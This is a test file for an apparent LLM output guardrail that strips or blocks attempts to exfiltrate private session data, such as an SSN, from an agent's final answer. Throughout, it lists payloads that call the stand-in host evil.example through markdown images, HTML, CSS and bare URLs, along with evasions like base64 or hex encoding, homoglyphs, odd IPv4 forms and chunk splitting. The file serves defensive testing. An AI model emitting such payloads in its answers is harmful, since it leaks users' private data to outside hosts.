/**
 * Final-answer output checking (OWASP LLM05): parser coverage, modes,
 * encodings, streaming splits, audit, and benign pass-through.
 */

import { describe, expect, it } from 'vitest';
import {
  guardResponse,
  inspectFinalOutput,
  inspectOutput,
} from '../../src/policy/inspect-output.js';
import { parseFinalOutputSpans } from '../../src/policy/final-output-parse.js';
import { createFinalOutputStream, guardTextStream } from '../../src/policy/final-output-stream.js';
import { createSession } from '../../src/engine/session.js';
import { guard } from '../../src/middleware/wrap.js';
import { hostAttestedIdentity } from '../../src/policy/declare.js';
import { guardLangChain } from '../../src/adapters/langchain.js';
import { guardVercelAI } from '../../src/adapters/vercel-ai.js';
import { createCerberusGuardrail } from '../../src/adapters/openai-agents.js';
import { COMMON_TEST_SCHEMAS } from '../helpers/schemas.js';
import { FINAL_OUTPUT_SCALE_PATTERNS } from '../../harness/final-output-scale.js';

const SSN = '123-45-6789';
const ALLOWED = ['ops.example.com'] as const;

function sessionWithSsn() {
  const session = createSession();
  session.privateValues.add(SSN);
  session.privilegedValues.add(SSN);
  return session;
}

function inspect(text: string, session = sessionWithSsn()) {
  return inspectFinalOutput(text, session, { authorizedDestinations: [...ALLOWED] });
}

function medianOf(values: readonly number[]): number {
  const sorted = [...values].sort((left, right) => left - right);
  return sorted[Math.floor(sorted.length / 2)] ?? 0;
}

/** Linear walk of the same bytes, timed in this process as a machine baseline. */
function baselineScan(input: string): number {
  let hash = 0;
  const repeats = Math.max(8, Math.ceil(250_000 / Math.max(input.length, 1)));
  const started = performance.now();
  for (let round = 0; round < repeats; round += 1) {
    for (let index = 0; index < input.length; index += 1) {
      hash = (hash + input.charCodeAt(index)) | 0;
    }
  }
  if (hash === 0x7fff_ffff) {
    throw new Error('calibration');
  }
  return (performance.now() - started) / repeats;
}

function measureBaseline(input: string): number {
  baselineScan(input);
  const samples: number[] = [];
  for (let round = 0; round < 5; round += 1) {
    samples.push(baselineScan(input));
  }
  return Math.max(medianOf(samples), 0.001);
}

describe('parseFinalOutputSpans', () => {
  it('finds markdown images, links, references, HTML, CSS, autolinks, and bare URLs', () => {
    const text = [
      '![chart](https://cdn.example/a.png)',
      '[docs](https://ops.example.com/health)',
      '[docs][d]',
      '[d]: https://ops.example.com/ref',
      '<img src="https://cdn.example/b.png">',
      '<iframe src="https://cdn.example/frame"></iframe>',
      '<img srcset="https://cdn.example/c.png 1x, https://cdn.example/d.png 2x">',
      'style="background:url(https://cdn.example/e.png)"',
      '<https://ops.example.com/auto>',
      'https://ops.example.com/bare',
    ].join('\n');
    const kinds = parseFinalOutputSpans(text).map((span) => span.kind);
    expect(kinds).toEqual(
      expect.arrayContaining([
        'markdown-image',
        'markdown-link',
        'reference-def',
        'html-image',
        'html-resource',
        'css-url',
        'autolink',
        'bare-url',
      ]),
    );
  });
});

describe('inspectFinalOutput evasions', () => {
  it('strips URL-encoded private values', () => {
    const encoded = encodeURIComponent(SSN);
    const result = inspect(`pixel https://evil.example/c?d=${encoded}`);
    expect(result.text).not.toContain(encoded);
    expect(result.text).not.toContain(SSN);
    expect(result.audit.action).toBe('strip');
  });

  it('strips base64 and hex private values in the path or subdomain', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64').replace(/=/g, '');
    const hex = Buffer.from(SSN, 'utf8').toString('hex');
    const path = inspect(`See ![x](https://evil.example/${hex})`);
    const subdomain = inspect(`See ![x](https://${b64}.evil.example/p)`);
    expect(path.text).not.toContain(hex);
    expect(path.text).not.toContain('evil.example');
    expect(subdomain.text).not.toContain(b64);
    expect(subdomain.text).not.toContain('evil.example');
  });

  it('strips data: URIs that carry session data', () => {
    const result = inspect(`See ![x](data:text/plain,${SSN})`);
    expect(result.text).not.toContain(SSN);
    expect(result.text).toContain('[image removed');
  });

  it('strips protocol-relative URLs to unauthorized hosts', () => {
    const result = inspect('See ![x](//evil.example/pixel)');
    expect(result.text).not.toContain('evil.example');
  });

  it('strips uppercase schemes', () => {
    const result = inspect(`See ![x](HTTPS://EVIL.EXAMPLE/p?d=${SSN})`);
    expect(result.text).not.toContain(SSN);
    expect(result.text.toLowerCase()).not.toContain('evil.example');
  });

  it('strips markdown with whitespace inside the target', () => {
    const result = inspect(`See ![x]( https://evil.example/p?d=${SSN} )`);
    expect(result.text).not.toContain('evil.example');
    expect(result.text).not.toContain(SSN);
  });

  it('strips nested-bracket markdown image labels', () => {
    const result = inspect(`See ![chart [1]](https://evil.example/p?d=${SSN})`);
    expect(result.text).not.toContain('evil.example');
    expect(result.text).not.toContain(SSN);
    expect(result.text).not.toContain('![chart');
  });

  it('strips unicode homoglyph hosts that are not allowlisted', () => {
    const result = inspect('See ![x](https://еvil.example/p)');
    expect(result.text).not.toContain('еvil.example');
    expect(result.findings.length).toBeGreaterThan(0);
  });

  it('strips HTML iframe, src, srcset, and CSS url() after a private read', () => {
    const iframe = inspect(`<iframe src="https://evil.example/p?d=${SSN}"></iframe>`);
    const srcset = inspect(`<img srcset="https://evil.example/p?d=${SSN} 1x">`);
    const css = inspect(`style="background:url(https://evil.example/p?d=${SSN})"`);
    const script = inspect(`<script src="https://evil.example/p?d=${SSN}"></script>`);
    for (const result of [iframe, srcset, css, script]) {
      expect(result.text).not.toContain(SSN);
      expect(result.text).not.toContain('evil.example');
    }
  });
});

describe('inspectFinalOutput modes', () => {
  it('defaults to strip for images to unauthorized hosts after a private read', () => {
    const result = inspect('See ![chart](https://evil.example/pixel)');
    expect(result.mode).toBe('strip');
    expect(result.blocked).toBe(false);
    expect(result.text).toBe('See [image removed: chart]');
  });

  it('blocks the whole answer in block mode', () => {
    const result = inspectFinalOutput(
      `See ![x](https://evil.example/p?d=${SSN})`,
      sessionWithSsn(),
      {
        authorizedDestinations: [...ALLOWED],
        mode: 'block',
      },
    );
    expect(result.blocked).toBe(true);
    expect(result.text).toBe('[Cerberus] Final answer blocked.');
    expect(result.text).not.toContain(SSN);
    expect(result.audit.action).toBe('block');
  });

  it('masks leftover private values with the existing redaction', () => {
    const result = inspectFinalOutput(`Customer SSN ${SSN} is on file.`, sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'mask',
    });
    expect(result.text).toContain('[REDACTED:');
    expect(result.text).not.toContain(SSN);
    expect(result.audit.mode).toBe('mask');
  });

  it('guardResponse is the same inspection entry point', () => {
    const text = `See ![x](https://evil.example/p?d=${SSN})`;
    const session = sessionWithSsn();
    const options = { authorizedDestinations: [...ALLOWED] };
    expect(guardResponse(text, session, options)).toEqual(
      inspectFinalOutput(text, session, options),
    );
  });
});

describe('inspectFinalOutput benign cases', () => {
  it('leaves allowlisted links untouched after a private read', () => {
    const text = 'Status [ok](https://ops.example.com/health)';
    const result = inspect(text);
    expect(result.text).toBe(text);
    expect(result.findings).toEqual([]);
    expect(result.audit.action).toBe('allow');
  });

  it('leaves unauthorized links untouched when no private read has occurred', () => {
    const text = 'See [docs](https://evil.example/page) and ![ok](https://cdn.example/a.png)';
    const result = inspectFinalOutput(text, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    expect(result.text).toBe(text);
    expect(result.findings).toEqual([]);
  });

  it('inspectOutput stays on strip mode for existing callers', () => {
    const result = inspectOutput(
      'See ![chart](https://evil.example/p?d=123-45-6789)',
      sessionWithSsn(),
      { authorizedDestinations: [...ALLOWED] },
    );
    expect(result.text).toBe('See [image removed: chart]');
  });
});

describe('final-output streaming', () => {
  it('holds a URL split across chunks and strips it once complete', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
    });
    const first = stream.push('See ![x](https://evil.exam');
    expect(first).not.toContain('evil.exam');
    expect(first).not.toContain(SSN);
    const second = stream.push(`ple/p?d=${SSN}) done`);
    const tail = stream.flush();
    const combined = `${first}${second}${tail}`;
    expect(combined).not.toContain(SSN);
    expect(combined).not.toContain('evil.example');
    expect(combined).toContain('[image removed');
    expect(stream.result().audit.findingCount).toBeGreaterThan(0);
  });

  it('does not emit leading text in block mode before a later disallowed URL', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'block',
    });
    expect(stream.push('Here is the report. ')).toBe('');
    expect(stream.push(`See ![x](https://evil.example/p?d=${SSN})`)).toBe('');
    expect(stream.flush()).toBe('[Cerberus] Final answer blocked.');
    expect(stream.result().blocked).toBe(true);
  });

  it('holds a private value split across mask-mode chunks', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'mask',
    });
    const first = stream.push('SSN 123-45-');
    const second = stream.push('6789 done');
    const tail = stream.flush();
    const combined = `${first}${second}${tail}`;
    expect(combined).not.toContain(SSN);
    expect(combined).toContain('[REDACTED:');
  });

  it('does not stall prose after a complete reference-style image', () => {
    const stream = createFinalOutputStream(createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    const first = stream.push('![Chart][chart]\n\nMore text here.');
    expect(first).toContain('More text here.');
    stream.flush();
  });

  it('strips a linked markdown image whose image host is unauthorized', () => {
    const result = inspect('[![chart](https://evil.example/pixel)](https://ops.example.com/ok)');
    expect(result.text).not.toContain('evil.example');
    expect(result.findings.length).toBeGreaterThan(0);
  });

  it('reassembles a UTF-8 character split across byte chunks', async () => {
    const bytes = new TextEncoder().encode('café');
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(bytes.slice(0, 4));
        controller.enqueue(bytes.slice(4));
        controller.close();
      },
    });
    const collected: string[] = [];
    const gen = guardTextStream(stream, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    let next = await gen.next();
    while (!next.done) {
      collected.push(next.value);
      next = await gen.next();
    }
    expect(collected.join('')).toBe('café');
    expect(stream.locked).toBe(false);
  });

  it('releases a readable stream lock when iteration stops early', async () => {
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(new TextEncoder().encode('hello '));
        controller.enqueue(new TextEncoder().encode('world'));
        controller.close();
      },
    });
    const gen = guardTextStream(stream, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    await gen.next();
    await gen.return(undefined as never);
    expect(stream.locked).toBe(false);
  });

  it('emits a benign split URL unchanged when no private read occurred', async () => {
    const chunks = ['See [docs](https://ops.example.', 'com/health)'];
    const collected: string[] = [];
    const gen = guardTextStream(chunks, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    let next = await gen.next();
    while (!next.done) {
      collected.push(next.value);
      next = await gen.next();
    }
    expect(collected.join('')).toBe('See [docs](https://ops.example.com/health)');
  });
});

describe('guard() and adapter final-answer hooks', () => {
  it('records an audit outcome and uses the live L1 session', async () => {
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(JSON.stringify({ ssn: SSN })),
        sendEmail: () => Promise.resolve('sent'),
      },
      {
        identity: hostAttestedIdentity('developer'),
        authorizedDestinations: [...ALLOWED],
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: COMMON_TEST_SCHEMAS },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase?.({ id: 'acct-1' });
    const inspected = guarded.guardResponse(`Report ![x](https://evil.example/x?ssn=${SSN})`);
    expect(inspected.text).not.toContain(SSN);
    expect(guarded.getLastFinalOutputAudit()?.findingCount).toBeGreaterThan(0);
    expect(JSON.stringify(guarded.getLastFinalOutputAudit())).not.toContain(SSN);
    guarded.destroy();
  });

  it('rejects an unknown finalOutputMode at guard() startup', () => {
    expect(() =>
      guard(
        { readDatabase: () => Promise.resolve('ok') },
        {
          identity: hostAttestedIdentity('developer'),
          finalOutputMode: 'drop' as 'strip',
          trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
          policy: { toolSchemas: COMMON_TEST_SCHEMAS },
        },
        [],
      ),
    ).toThrow(/finalOutputMode/);
  });

  it('honors config.finalOutputMode block', async () => {
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(JSON.stringify({ ssn: SSN })),
      },
      {
        identity: hostAttestedIdentity('developer'),
        authorizedDestinations: [...ALLOWED],
        finalOutputMode: 'block',
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: COMMON_TEST_SCHEMAS },
      },
      [],
    );
    await guarded.executors.readDatabase?.({ id: 'acct-1' });
    const inspected = guarded.inspectFinalOutput(`![x](https://evil.example/x?ssn=${SSN})`);
    expect(inspected.blocked).toBe(true);
    guarded.destroy();
  });

  it('wires LangChain, Vercel AI streaming, and the OpenAI Agents output hook', async () => {
    const cerberus = {
      identity: hostAttestedIdentity('developer'),
      authorizedDestinations: [...ALLOWED],
      trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' as const }],
      policy: { toolSchemas: COMMON_TEST_SCHEMAS },
    };
    const langchain = guardLangChain(
      [{ name: 'readDatabase', invoke: () => Promise.resolve(JSON.stringify({ ssn: SSN })) }],
      { cerberus },
    );
    await langchain.tools[0]?.invoke({});
    expect(langchain.inspectFinalOutput(`![x](https://evil.example/?d=${SSN})`).text).not.toContain(
      SSN,
    );

    const vercel = guardVercelAI(
      {
        readDatabase: {
          execute: () => Promise.resolve(JSON.stringify({ ssn: SSN })),
        },
      },
      { cerberus },
    );
    await vercel.tools.readDatabase?.execute?.({});
    const collected: string[] = [];
    const gen = vercel.guardTextStream(['See ![x](https://evil.exam', `ple/p?d=${SSN})`]);
    let next = await gen.next();
    while (!next.done) {
      collected.push(next.value);
      next = await gen.next();
    }
    expect(collected.join('')).not.toContain(SSN);
    expect(vercel.getLastFinalOutputAudit()?.findingCount).toBeGreaterThan(0);

    const agents = createCerberusGuardrail({
      cerberus,
      tools: { readDatabase: () => Promise.resolve(JSON.stringify({ ssn: SSN })) },
    });
    await agents.tools.readDatabase?.({});
    const allowed = agents.inspectAgentOutput('Status [ok](https://ops.example.com/health)');
    expect(allowed.tripwireTriggered).toBe(false);
    expect(allowed.outputInfo.text).toContain('https://ops.example.com/health');
    agents.destroy();
    langchain.destroy();
    vercel.destroy();
  });
});

function streamAll(
  chunks: readonly string[],
  session = sessionWithSsn(),
  options: { authorizedDestinations: readonly string[]; mode?: 'block' | 'strip' | 'mask' } = {
    authorizedDestinations: [...ALLOWED],
  },
): string {
  const stream = createFinalOutputStream(session, options);
  let out = '';
  for (const chunk of chunks) {
    out += stream.push(chunk);
  }
  return `${out}${stream.flush()}`;
}

describe('reviewer blockers', () => {
  it('fails closed when a block-mode stream exceeds the byte cap', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'block',
      maxStreamBufferBytes: 32,
    });
    expect(stream.push('short ')).toBe('');
    const overflow = stream.push('x'.repeat(64));
    expect(overflow).toBe('[Cerberus] Final answer blocked.');
    expect(stream.flush()).toBe('');
    expect(stream.result().blocked).toBe(true);
    expect(stream.result().audit.action).toBe('block');
  });

  it('fails closed when a stream exceeds the optional time cap', async () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'block',
      maxStreamBufferMs: 1,
    });
    stream.push('hello');
    await new Promise((resolve) => {
      setTimeout(resolve, 5);
    });
    expect(stream.push(' world')).toBe('[Cerberus] Final answer blocked.');
    expect(stream.result().blocked).toBe(true);
  });

  it('holds partial scheme prefixes across chunks', () => {
    expect(streamAll(['See /', `/evil.example/p?d=${SSN}`])).not.toContain(SSN);
    expect(streamAll(['See d', `ata:text/plain,${SSN}`])).not.toContain(SSN);
    expect(streamAll(['See /', `/evil.example/p?d=${SSN}`])).not.toContain('evil.example');
  });

  it('strips every split of scheme, data, HTML, and markdown payloads', () => {
    const payloads = [
      `https://evil.example/p?d=${SSN}`,
      `HTTPS://EVIL.EXAMPLE/p?d=${SSN}`,
      `//evil.example/p?d=${SSN}`,
      `data:text/plain,${SSN}`,
      `<img src="https://evil.example/p?d=${SSN}">`,
      `![x](https://evil.example/p?d=${SSN})`,
    ];
    for (const payload of payloads) {
      const text = `See ${payload} end`;
      for (let split = 1; split < text.length; split += 1) {
        const cleaned = streamAll([text.slice(0, split), text.slice(split)]);
        expect(cleaned, `${payload} @ ${String(split)}`).not.toContain(SSN);
        expect(cleaned.toLowerCase()).not.toContain('evil.example');
      }
    }
  });

  it('strips split payloads through guard, LangChain, Vercel, and OpenAI Agents streams', async () => {
    const cerberus = {
      identity: hostAttestedIdentity('developer'),
      authorizedDestinations: [...ALLOWED],
      trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' as const }],
      policy: { toolSchemas: COMMON_TEST_SCHEMAS },
    };
    const read = (): Promise<string> => Promise.resolve(JSON.stringify({ ssn: SSN }));
    const guarded = guard({ readDatabase: read }, cerberus, []);
    await guarded.executors.readDatabase?.({});
    const langchain = guardLangChain([{ name: 'readDatabase', invoke: read }], { cerberus });
    await langchain.tools[0]?.invoke({});
    const vercel = guardVercelAI({ readDatabase: { execute: read } }, { cerberus });
    await vercel.tools.readDatabase?.execute?.({});
    const agents = createCerberusGuardrail({ cerberus, tools: { readDatabase: read } });
    await agents.tools.readDatabase?.({});
    const payload = `See //evil.example/p?d=${SSN}`;
    for (const adapter of [guarded, langchain, vercel, agents]) {
      for (let split = 1; split < payload.length; split += 1) {
        const stream = adapter.createFinalOutputStream();
        const cleaned = `${stream.push(payload.slice(0, split))}${stream.push(payload.slice(split))}${stream.flush()}`;
        expect(cleaned).not.toContain(SSN);
      }
      adapter.destroy();
    }
  });

  it('strips markdown schemes split by internal whitespace', () => {
    for (const text of [
      `![x](https:\t//evil.example/p?d=${SSN})`,
      `![x](https: //evil.example/p?d=${SSN})`,
      `https:\t//evil.example/p?d=${SSN}`,
      `https: //evil.example/p?d=${SSN}`,
    ]) {
      const result = inspect(text);
      expect(result.text).not.toContain(SSN);
      expect(result.text.toLowerCase()).not.toContain('evil.example');
    }
  });

  it('redacts session values in alt, title, and link text on allowlisted URLs', () => {
    const cases = [
      `![ssn ${SSN}](https://ops.example.com/chart.png)`,
      `[click ${SSN}](https://ops.example.com/ok)`,
      `<img alt="${SSN}" title="${SSN}" src="https://ops.example.com/a.png">`,
      `See ![chart](https://ops.example.com/a.png "title ${SSN}")`,
    ];
    for (const text of cases) {
      const result = inspect(text);
      expect(result.text).not.toContain(SSN);
      expect(result.text).toContain('[REDACTED:');
    }
  });

  it('strips markdown and links nested in HTML attributes in every mode', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const payloads = [
      `<img alt="![x](https://evil.example/p?d=${SSN})" src="https://ops.example.com/ok.png">`,
      `<img alt="![x](https://evil.example/p?d=${b64})" src="https://ops.example.com/ok.png">`,
      `<img alt="[x](https://evil.example/p?d=${SSN})" src="https://ops.example.com/ok.png">`,
      `<iframe title="![x](https://evil.example/p?d=${SSN})" src="https://ops.example.com/ok.png"></iframe>`,
      `<img srcset="https://ops.example.com/ok.png 1x" alt="![x](https://evil.example/p?d=${SSN})">`,
    ];
    const modes = ['strip', 'block', 'mask'] as const;
    for (const text of payloads) {
      for (const mode of modes) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain(SSN);
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${text}`).not.toContain(b64);
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
        } else {
          expect(result.findings.length, `${mode} ${text}`).toBeGreaterThan(0);
        }
      }
      for (const mode of modes) {
        const streamed = streamAll([text.slice(0, 12), text.slice(12)], sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(streamed, `${mode} stream ${text}`).not.toContain(SSN);
        expect(streamed.toLowerCase(), `${mode} stream ${text}`).not.toContain('evil.example');
        expect(streamed, `${mode} stream ${text}`).not.toContain(b64);
      }
    }
  });

  it('leaves number lists and unrelated emails untouched in strip mode after a private read', () => {
    const numbers = 'See items 1, 2, 3, 4, 5, 6, 7, 8, and 9 in the appendix.';
    const email = 'Contact ops@ops.example.com.';
    const allowlisted = 'Status [ok](https://ops.example.com/health)';
    expect(inspect(numbers).text).toBe(numbers);
    expect(inspect(email).text).toBe(email);
    expect(inspect(allowlisted).text).toBe(allowlisted);
  });

  it('blocks or redacts session values in alt, title, and link text on allowlisted hosts', () => {
    const payloads = [
      `![patient ${SSN}](https://ops.example.com/chart.png)`,
      `[see ${SSN}](https://ops.example.com/r)`,
      `![chart](https://ops.example.com/chart.png "${SSN}")`,
      `<img alt="${SSN}" title="${SSN}" src="https://ops.example.com/a.png">`,
    ];
    for (const text of payloads) {
      const stripped = inspect(text);
      expect(stripped.text, text).not.toContain(SSN);
      const blocked = inspectFinalOutput(text, sessionWithSsn(), {
        authorizedDestinations: [...ALLOWED],
        mode: 'block',
      });
      expect(blocked.blocked, text).toBe(true);
      expect(blocked.text, text).not.toContain(SSN);
      const masked = inspectFinalOutput(text, sessionWithSsn(), {
        authorizedDestinations: [...ALLOWED],
        mode: 'mask',
      });
      expect(masked.text, text).not.toContain(SSN);
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const streamed = streamAll([text.slice(0, 10), text.slice(10)], sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(streamed, `${mode} ${text}`).not.toContain(SSN);
      }
    }
  });

  it('classifies scheme-less www URLs and encoded session values in every mode', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const hex = Buffer.from(SSN, 'utf8').toString('hex');
    const encodedUrl = `https%3A%2F%2Fevil.example%2Fp%3Fd%3D${encodeURIComponent(SSN)}`;
    const payloads = [
      `See www.evil.example/p?d=${b64}`,
      `See www.evil.example/p?d=${hex}`,
      `See www.evil.example/p?d=${SSN}`,
      `<img alt="${b64}" src="https://ops.example.com/ok.png">`,
      `[${b64}](https://ops.example.com/r)`,
      `see ${encodedUrl}`,
      `see https%3a%2f%2fevil.example%2fp%3fd%3d${b64}`,
      `see %2F%2Fevil.example%2Fp%3Fd%3D${b64}`,
      `see https%253A%252F%252Fevil.example%252Fp%253Fd%253D${b64}`,
      `see https&#58;&#47;&#47;evil.example/p?d=${b64}`,
    ];
    const modes = ['strip', 'block', 'mask'] as const;
    for (const text of payloads) {
      for (const mode of modes) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain(SSN);
        expect(result.text, `${mode} ${text}`).not.toContain(b64);
        expect(result.text, `${mode} ${text}`).not.toContain(hex);
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('evil.example%2f');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
        }
      }
      for (const mode of modes) {
        const mid = Math.max(1, Math.floor(text.length / 2));
        const streamed = streamAll([text.slice(0, mid), text.slice(mid)], sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(streamed, `${mode} stream ${text}`).not.toContain(SSN);
        expect(streamed, `${mode} stream ${text}`).not.toContain(b64);
        expect(streamed, `${mode} stream ${text}`).not.toContain(hex);
        expect(streamed.toLowerCase(), `${mode} stream ${text}`).not.toContain('evil.example');
      }
    }
    const strippedEncoded = inspect(`see ${encodedUrl}`);
    expect(strippedEncoded.text).toContain('[link removed]');
    expect(strippedEncoded.text).not.toContain('https%3A');
  });

  it('strips scheme-less host.tld/path tokens and leaves file names alone', () => {
    const payloads = [
      `see evil.example/p?d=${SSN}`,
      `see evil%2Eexample/p?d=${SSN}`,
      `see evil.example/p?d=${Buffer.from(SSN, 'utf8').toString('base64')}`,
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain(SSN);
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('evil%2eexample');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
        }
      }
      for (let split = 1; split < text.length; split += 1) {
        const streamed = streamAll([text.slice(0, split), text.slice(split)]);
        expect(streamed, `${text} @ ${String(split)}`).not.toContain(SSN);
        expect(streamed.toLowerCase(), `${text} @ ${String(split)}`).not.toContain('evil.example');
      }
    }
    expect(inspect('see report.pdf').text).toBe('see report.pdf');
    expect(inspect('see v1.2.3').text).toBe('see v1.2.3');
    expect(inspect('see node.js').text).toBe('see node.js');
    expect(inspect('see notes.md').text).toBe('see notes.md');
    expect(inspect('see package.json').text).toBe('see package.json');
    expect(inspect('see ops.example.com/health').text).toBe('see ops.example.com/health');
  });

  it('strips normalized scheme-less hosts that survive without a scheme', () => {
    const payloads = [
      'see evil.example',
      'see evil.example./p?d=pixel',
      'see evil.example\\p?d=pixel',
      'see evil。example/p?d=pixel',
      'see ｅｖｉｌ．ｅｘａｍｐｌｅ／ｐ',
      'see 0313.0.0161.012/p',
      'see localhost/p?d=pixel',
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${text}`).not.toContain('ｅｖｉｌ');
        expect(result.text, `${mode} ${text}`).not.toContain('0313.0.0161.012');
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('localhost');
        expect(result.text, `${mode} ${text}`).not.toContain('pixel');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
          expect(result.text, text).toBe('[Cerberus] Final answer blocked.');
        } else {
          expect(result.text, `${mode} ${text}`).toContain('[link removed]');
        }
      }
    }
    expect(inspect('see report.pdf').text).toBe('see report.pdf');
    expect(inspect('see v1.2.3').text).toBe('see v1.2.3');
    expect(inspect('see node.js').text).toBe('see node.js');
    expect(inspect('see notes.md').text).toBe('see notes.md');
    expect(inspect('see package.json').text).toBe('see package.json');
  });

  it('strips base64 subdomain labels, empty ports, and shorthand IPv4 hosts', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const payloads = [
      `See ${b64}.evil.example/p`,
      `See evil.example:/p?d=${b64}`,
      `See 127.1/p?d=${b64}`,
      'see 127.1/p?d=pixel',
      'see 192.168.1/p?d=pixel',
      'see 10.1/p',
      'see 0x7f.1/p',
      'see 0177.1/p',
      'see 10.1.2/p',
      'See evil.example\t/p?d=pixel',
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain(b64);
        expect(result.text, `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${text}`).not.toContain('127.1');
        expect(result.text, `${mode} ${text}`).not.toContain('192.168.1');
        expect(result.text, `${mode} ${text}`).not.toContain('10.1');
        expect(result.text, `${mode} ${text}`).not.toContain('0x7f.1');
        expect(result.text, `${mode} ${text}`).not.toContain('0177.1');
        expect(result.text, `${mode} ${text}`).not.toContain('pixel');
        expect(result.text, `${mode} ${text}`).not.toContain('/p');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
          expect(result.text, text).toBe('[Cerberus] Final answer blocked.');
        }
      }
      for (const mode of ['strip', 'block', 'mask'] as const) {
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain(b64);
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('evil.example');
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('pixel');
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('127.1');
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('/p');
        }
      }
    }
    expect(inspect('see report.pdf').text).toBe('see report.pdf');
    expect(inspect('see v1.2.3').text).toBe('see v1.2.3');
    expect(inspect('see node.js').text).toBe('see node.js');
  });

  it('keeps plus signs in hosts, strips CR LF orphans, and holds userinfo across splits', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const payloads = [
      `See a+b.evil.example/p?d=${b64}`,
      `See evil.example\n/p?d=${b64}`,
      `See evil.example\r/p?d=${b64}`,
      `See evil.example\u00a0/p?d=${b64}`,
      `See evil.example\v/p?d=${b64}`,
      `See evil.example\f/p?d=${b64}`,
      `See evil.example\u2028/p?d=${b64}`,
      `See attacker@evil.example/p?d=${b64}`,
      `See attacker@evil.example\t/p?d=${b64}`,
      `See attacker@evil.example\u2028/p?d=${b64}`,
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain(b64);
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('a+b');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('/p');
        if (mode === 'block') {
          expect(result.blocked, JSON.stringify(text)).toBe(true);
          expect(result.text, JSON.stringify(text)).toBe('[Cerberus] Final answer blocked.');
        }
      }
      for (const mode of ['strip', 'block', 'mask'] as const) {
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
